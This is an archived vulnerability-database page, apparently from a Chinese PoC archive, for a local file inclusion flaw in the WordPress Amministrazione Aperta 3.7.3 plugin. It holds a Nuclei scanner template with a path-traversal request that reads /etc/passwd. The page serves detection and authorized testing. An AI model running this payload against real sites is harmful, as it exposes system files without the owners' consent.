---
title: 'amministrazione-aperta-lfi: WordPress Amministrazione Aperta 3.7.3 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Amministrazione Aporda
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/amministrazione-aperta-lfi.yaml
biupoc_url: https://poc.biu.life/ti/BGjmj8NjVYrMK-SurMOONW1D7Vms2o6S5baNLs8iePrQGlCXUStcqqEK4KgUGu7HAUismGa5Acozp1l4zp-jNbooE8bjdkvY1ZnagHTd8bP2sH6bzIEt2IC1MVRhgy_UfQ
references:
- https://www.exploit-db.com/exploits/50838
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/amministrazione-aperta/amministrazione-aperta-373-admin-local-file-inclusion
- https://nvd.nist.gov/vuln/detail/CVE-2022-50956
- https://github.com/projectdiscovery/nuclei-templates/issues/4137
- https://www.vulncheck.com/advisories/wordpress-plugin-amministrazione-aperta-local-file-read
- https://cve.imfht.com/detail/CVE-2022-50956?lang=en
- https://github.com/projectdiscovery/nuclei-templates/blob/master/vulnerabilities/wordpress/amministrazione-aperta-lfi.yaml
- https://cxsecurity.com/issue/WLB-2022030108
- https://cloud.tencent.com/developer/article/1985186
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/amministrazione-aperta
---

# amministrazione-aperta-lfi: WordPress Amministrazione Aperta 3.7.3 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BGjmj8NjVYrMK-SurMOONW1D7Vms2o6S5baNLs8iePrQGlCXUStcqqEK4KgUGu7HAUismGa5Acozp1l4zp-jNbooE8bjdkvY1ZnagHTd8bP2sH6bzIEt2IC1MVRhgy_UfQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Amministrazione Aporda
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Amministrazione Aperta 3.7.3 is vulnerable to local file inclusion.

## PoC

```yaml
id: amministrazione-aperta-lfi

info:
  name: WordPress Amministrazione Aperta 3.7.3 - Local File Inclusion
  author: daffainfo,Splint3r7
  severity: high
  description: WordPress Amministrazione Aperta 3.7.3 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/50838
    - https://wordpress.org/plugins/amministrazione-aperta
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: wp-plugin,lfi,wp,edb,wordpress,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/amministrazione-aperta/wpgov/dispatcher.php?open=../../../../../../../../../../etc/passwd'

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206c9d931aa86cbdd164741e6351666d8c45b2fde04d96139667e2f1795afd2539022100dc4dc91bf9db1c418c4e952001e82bf4ed5a12de7523651205025a3fcd0a0c62:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_amministrazione-aperta-lfi-wordpress-amministrazione-aperta-3-7-3-local-file-inclusion.yaml`](../../pocs/2025/2025_amministrazione-aperta-lfi-wordpress-amministrazione-aperta-3-7-3-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/amministrazione-aperta-lfi.yaml
- https://www.exploit-db.com/exploits/50838
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/amministrazione-aperta/amministrazione-aperta-373-admin-local-file-inclusion
- https://nvd.nist.gov/vuln/detail/CVE-2022-50956
- https://github.com/projectdiscovery/nuclei-templates/issues/4137
- https://www.vulncheck.com/advisories/wordpress-plugin-amministrazione-aperta-local-file-read
- https://cve.imfht.com/detail/CVE-2022-50956?lang=en
- https://github.com/projectdiscovery/nuclei-templates/blob/master/vulnerabilities/wordpress/amministrazione-aperta-lfi.yaml
- https://cxsecurity.com/issue/WLB-2022030108
- https://cloud.tencent.com/developer/article/1985186
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/amministrazione-aperta
